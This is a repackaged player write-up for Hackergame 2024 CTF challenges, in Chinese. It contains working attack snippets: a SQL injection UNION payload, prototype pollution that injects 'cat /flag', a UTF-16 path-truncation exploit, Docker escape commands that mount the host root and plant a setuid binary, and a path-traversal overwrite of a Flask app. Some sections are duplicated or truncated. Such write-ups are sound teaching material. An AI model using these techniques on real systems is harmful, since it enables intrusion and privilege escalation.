# Jemmy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ADFA2AFD9E368F85`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Jemmy/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

战队的主页是 NebuTerm https://www.nebuu.la，本能地打了个ls -la就能看到有.flag文件 <REDACTED_FLAG> 拿到这个flag之后，看到没有发送http请求，说明flag已经全在网页源代码里了~扒了一下源码，又发现了一些很奇怪base64，发现是env命令对应的，打一下就能看到flag了 <REDACTED_FLAG>

## Concept

战队的主页是 NebuTerm https://www.nebuu.la，本能地打了个ls -la就能看到有.flag文件 <REDACTED_FLAG> 拿到这个flag之后，看到没有发送http请求，说明flag已经全在网页源代码里了~扒了一下源码，又发现了一些很奇怪base64，发现是env命令对应的，打一下就能看到flag了 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Jemmy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 比大小王
- 不宽的宽字符
- Node.js is Web Scale
- PaoluGPT

## Tools

python, pwntools, file, docker

## Phases

### analysis: 比大小王

这道题我最开始想写个python脚本提交请求的，但是莫名总被拦截异常提交，不知道是交得太快还是验证了User-Agent吗？我以为HackerGame都不会限制User-Agent呢 写了个脚本，直接贴到console里就可以了~ for (var i = 0; i state.values[i][1]) {result = '>'} state.inputs.push(result); } submit(state.inputs) <REDACTED_FLAG>

### analysis: 不宽的宽字符

刚开始我还以为是要用到C++的重载，导致函数对于char *和wchar_t *的效果不同。结果实际上我想复杂了…做出来都懵了，小A是指用了一个字符的文件名做检验吗？？？

```python
from pwn import *

io = remote('{target_ip}', 14202)
io.recvuntil(b'Please input your token: \n')
io.sendline(b'1411:MEQCIAplFMrlOcSGiuyvXbD2viXkZel+YtLmOBzUXj48+rzXAiBrX2C/xRLIxhAn+TJYUsQtGEDzpleulEFWzyijebwTXA==')

io.recvuntil(b"Enter filename. I'll append 'you_cant_get_the_flag' to it:\r\n")
payload = b'Z:\\theflag\x00"'

s = payload.decode('utf-16')
print(s)
u8 = s.encode('utf-8')
print(u8)
print(s.encode('utf-16')[2:])
io.sendline(u8)

print(io.recvall())
```

### analysis: Node.js is Web Scale

这当然是常见的原型链污染咯~ 随便设一个变量a，将其a.proto.proto.flag设为cat /flag。a.proto是String，再proto就是Object了。而正好题目源代码中的cmds就是一个Object 所以之后就在访问cmds.flag就可以得到cat /flag了。再访问?cmd=flag就可以拿到flag了~ <REDACTED_FLAG>

Documented artifact:
let cmds = {
  getsource: "cat server.js",
  test: "echo 'hello, world!'",
};

### analysis: PaoluGPT

第一小题直接穷举就好咯 第二小题是SQL注入，随便UNION SELECT一下列出来所有的ID在再穷举 或者可能改一下SQL语句直接查询flag也行吧，但我就没再继续研究了~

```bash
/view?conversation_id=%27%20UNION%20SELECT%20(SELECT%20GROUP_CONCAT(id)%20FROM%20messages),%272
```

### analysis: 强大的正则表达式

第一小题其实很好解，但我又想复杂了。最开始一上来就想构造状态机，看到很多人解出这道题才感到不对劲。 可以看到维基百科上 Divisibility rule - Wikipedia 所以说最终的表达式是 第二小题其实也不复杂，我在StackExchange上找到一个回答 algorithms - How to convert finite automata to regular expressions? - Computer Science Stack Exchange 按照这个方法即可写出状态机。这一题比较简单因为初始状态和最终状态是相同的，第三小题就稍微困难一些。 第三小题的话，其实可以理解为我们最初出发的状态是0，而最终状态是7，最后我们要表达的是从0到7所有的路径。上述链接里的回答好像稍微有一点点错误。 当我们删除了除了0和7之外的所有状态后，需要将0->7->0再合并到0中，7->0->7也合并到7中，最后构造一条0->7的路径就可以了。所以与第二小题不同的是

Documented artifact:
If the thousands digit is even, the number formed by the last three digits must be divisible by 16.	254,176: 176.
If the thousands digit is odd, the number formed by the last three digits must be 8 times an odd number.	3408: 408 = 8 x 51.

**Expected:** (0|1|2|3|4|5|6|7|8|9)*(((0|2|4|6|8)(000|016|032|048|064|080|096|112|128|144|160|176|192|208|224|240|256|272|288|304|320|336|352|368|384|400|416|432|448|464|480|496|512|528|544|560|576|592|608|624|640|656|672|688|704|720|736|752|768|784|800|816|832|848|864|880|896|912|928|944|960|976|992))|((1|3|5|7|9)(008|024|040|056|072|088|104|120|136|152|168|184|200|216|232|248|264|280|296|312|328|344|360|376|392|408|424|440|456|472|488|504|520|536|552|568|584|600|616|632|648|664|680|696|712|728|744|760|776|792|808|824|840|856|872|888|904|920|936|952|968|984|1000)))

### analysis: 强大的正则表达式 (command 2)

第一小题其实很好解，但我又想复杂了。最开始一上来就想构造状态机，看到很多人解出这道题才感到不对劲。 可以看到维基百科上 Divisibility rule - Wikipedia 所以说最终的表达式是 第二小题其实也不复杂，我在StackExchange上找到一个回答 algorithms - How to convert finite automata to regular expressions? - Computer Science Stack Exchange 按照这个方法即可写出状态机。这一题比较简单因为初始状态和最终状态是相同的，第三小题就稍微困难一些。 第三小题的话，其实可以理解为我们最初出发的状态是0，而最终状态是7，最后我们要表达的是从0到7所有的路径。上述链接里的回答好像稍微有一点点错误。 当我们删除了除了0和7之外的所有状态后，需要将0->7->0再合并到0中，7->0->7也合并到7中，最后构造一条0->7的路径就可以了。所以与第二小题不同的是

```python
S00 = (machine.M[0][0] | (machine.M[0][7] + machine.M[7][7].star() + machine.M[7][0]))
S77 = (machine.M[7][7] | (machine.M[7][0] + machine.M[0][0].star() + machine.M[0][7]))
sss = S00.star() + machine.M[0][7] + S77.star()
```

**Expected:** (0|1|2|3|4|5|6|7|8|9)*(((0|2|4|6|8)(000|016|032|048|064|080|096|112|128|144|160|176|192|208|224|240|256|272|288|304|320|336|352|368|384|400|416|432|448|464|480|496|512|528|544|560|576|592|608|624|640|656|672|688|704|720|736|752|768|784|800|816|832|848|864|880|896|912|928|944|960|976|992))|((1|3|5|7|9)(008|024|040|056|072|088|104|120|136|152|168|184|200|216|232|248|264|280|296|312|328|344|360|376|392|408|424|440|456|472|488|504|520|536|552|568|584|600|616|632|648|664|680|696|712|728|744|760|776|792|808|824|840|856|872|888|904|920|936|952|968|984|1000)))

### analysis: 惜字如金

这道题可是连续三届都出现了！我跟这道题还挺有缘的~连续三年都解出来了 第一题很简单~就是直接补全python就可以了 第二题其实应该是要用线性代数的，但实际上用z3也就可以直接出了。 第三题我想了想，感觉爆破是不太可能的，还需要在考虑考虑。看到题目的代码写了那么一大串告诉你具体的错误位置，但是前提是你能够碰撞上一个已知的CRC，但是已经知道CRC了难道还会不知道这一行的具体内容吗？ 呵~还真就是这样！瞄到一眼题目最后的answer_c，突然想到它会不会正好也是一个有效的CRC呢？验证了一下发现确实就是这样的。 所以说我们只要构造一些内容，使得这一行的CRC在base85编码后正好等于answer_c就可以了，剩下的就是很模板的利用线性代数构造CRC了~ 第三题的flag真的很讽刺哦~

Documented artifact:
<REDACTED_FLAG>
<REDACTED_FLAG>
<REDACTED_FLAG>

### analysis: Docker for Everyone Plus

这道题的ZModem真的有点折磨人了，不知道这是什么上古时期的协议。费了半天劲找到secureCRT能够支持，终于算是知道怎么传输文件了。 第一小题还是比较简单的，只要将外部根目录挂载进docker内部就行了。需要注意的是flag是/dev/vdb的软链接，所以要把这个block设备一同挂载进去 第二小题可以发现增加了--security-opt=no-new-privileges选项，如果真的加载了这个选项是不会有额外权限的，那怎么办呢？ 其实这个选项是可以override的，只要再后面再写一遍--security-opt="no-new-privileges=false"就可以了 真正增加困难的是，这一次不允许用-device选项挂载/dev/vdb了，这就意味着我们必须再docker外获得root权限才可以。用mount命令研究了一下文件挂载选项，发现大部分的地方都是ro,nosuid的，只有/var/lib/docker是个例外，这意味着我们可以再docker里访问这个路径，在里面放置一个suid文件来读取flag

Documented artifact:
gunzip hack.tar.gz
sudo docker image load < hack.tar
sudo docker run --rm -u 1000:1000 --ipc=host --device=/dev/vdb -it -v /:/outside hack

### analysis: Docker for Everyone Plus (command 2)

这道题的ZModem真的有点折磨人了，不知道这是什么上古时期的协议。费了半天劲找到secureCRT能够支持，终于算是知道怎么传输文件了。 第一小题还是比较简单的，只要将外部根目录挂载进docker内部就行了。需要注意的是flag是/dev/vdb的软链接，所以要把这个block设备一同挂载进去 第二小题可以发现增加了--security-opt=no-new-privileges选项，如果真的加载了这个选项是不会有额外权限的，那怎么办呢？ 其实这个选项是可以override的，只要再后面再写一遍--security-opt="no-new-privileges=false"就可以了 真正增加困难的是，这一次不允许用-device选项挂载/dev/vdb了，这就意味着我们必须再docker外获得root权限才可以。用mount命令研究了一下文件挂载选项，发现大部分的地方都是ro,nosuid的，只有/var/lib/docker是个例外，这意味着我们可以再docker里访问这个路径，在里面放置一个suid文件来读取flag

Documented artifact:
base64 -d  hack.tar.gz
gunzip hack.tar.gz
sudo docker image load < hack.tar
sudo docker run --rm --security-opt=no-new-privileges -u 1000:1000 --security-opt="no-new-privileges=false" --ipc=host -it -v /:/outside hack

chmod 755 /outside/var/lib/docker
cp /bin/helper /outside/var/lib/docker
chmod +s /outside/var/lib/docker

### analysis: RISC-V：虎胆龙威

这道题挺有意思的，很早之前就听说一生一芯但一直没有开始参加，这次正好研究一下RISC-V看看。 第一题我可能想复杂了，完全没有想到bez还可以继续使用。以为要通过jr跳转函数指针的方式来实现分支跳转，我调了好长时间的bug哦。 第二题的话，直接将数据读取到寄存器中排序再写入即可，稍微写写汇编还是死挺简单的。

```python
lines = []

lines.append(".section .text")
lines.append("_start:")

read_ptr = 0xf80
write_ptr = 0xf40
final_ptr = 0xfc0

registers = ['s0', 's1', 's2', 's3', 's4', 's5', 's6', 's7', 's8', 's9', 's10', 's11', 't2', 't3', 't4', 't5']

lines.append(f"    la a0, {hex(read_ptr)}")
lines.append(f"    la a1, {hex(final_ptr)}")

for i in range(16):
    lines.append(f"    lw {registers[i]}, {i * 4}(a0)")

for i in range(0, 16):

    for j in range(i + 1, 16):
        lines.append(f"_sort_{i}_{j}_start:")

        lines.append(f"    bltu {registers[i]}, {registers[j]}, _sort_{i}_{j}_noswap")
        lines.append(f"    mv t0, {registers[i]}")
        lines.append(f"    mv {registers[i]}, {registers[j]}")
        lines.append(f"    mv {registers[j]}, t0")
        lines.append(f"_sort_{i}_{j}_noswap:")
        lines.append(f"_sort_{i}_{j}_end:")
    lines.append(f"    sw {registers[i]}, {i * 4}(a1)")

lines.append("_end:")
lines.append("    j _end")

with open("riscv.S", "w") as f:
    f.write("\n".join(lines))
    f.write("\n")
    f.close()
```

### analysis: 禁止内卷

上传文件的时候，给文件名前加上../就可以穿透目录，上传到任意的地方去。由于flask开了reload，如果我们覆盖flask的app.py，就可以让我们上传的app.py运行起来。修改一下app.py，加上这一段就可以愉快地下载flag了！

```python
@app.route("/download", methods=["GET"])
def download_file():
    # Get the filename parameter from the query string
    filename = request.args.get("filename")
    
    # Check if the filename is provided
    if not filename:
        return "Filename parameter is required.", 400

    # Ensure the file exists and is an absolute path
    if not os.path.isabs(filename) or not os.path.isfile(filename):
        return "Invalid file path.", 404

    try:
        # Send the file for download
        return send_file(filename)
    except Exception as e:
        # Handle any exceptions that might occur
        return str(e), 500
```

### analysis: 零知识数独

第一问我我我居然是手动填的？！看了看这稀烂的js代码，我居然不知道要如何直接拿flag。 第二题就是零知识证明的一个入门了~自己算出了矩阵之后写好input.json，依次执行即可 第三题看了一下代码，发现gt_zero_signals[i][j] 0);这一行跟其他地方不一样，搜索了一下发现，<==是加入了证明的约束；而<--是没有加入要证明的计算规则。也就是说<--只是告知prover要这样算，但是verifier从proof中并不能确信prover一定是这样计算的。 有了这个思路就好办了~我们可以直接改成gt_zero_signals[i][j] <-- 1;，通过这个新的circom生成witness，再利用witness证明生成proof即可。 虽然做出来了这道题，但我感觉还是感觉直接互换witness是一个很冒险的操作，但神奇的是这两个circom居然就兼容了。否则的话也要按照 Hacking Underconstrained Circom Circuits With Fake Proofs - RareSkills 解析witness里的symbol，那可是太费劲了。

```bash
snarkjs calculatewitness sudoku.wasm input.json

snarkjs proof sudoku.zkey witness.wtns proof.json public.json

snarkjs groth16 verify verification_key.json public.json proof.json
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Jemmy/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
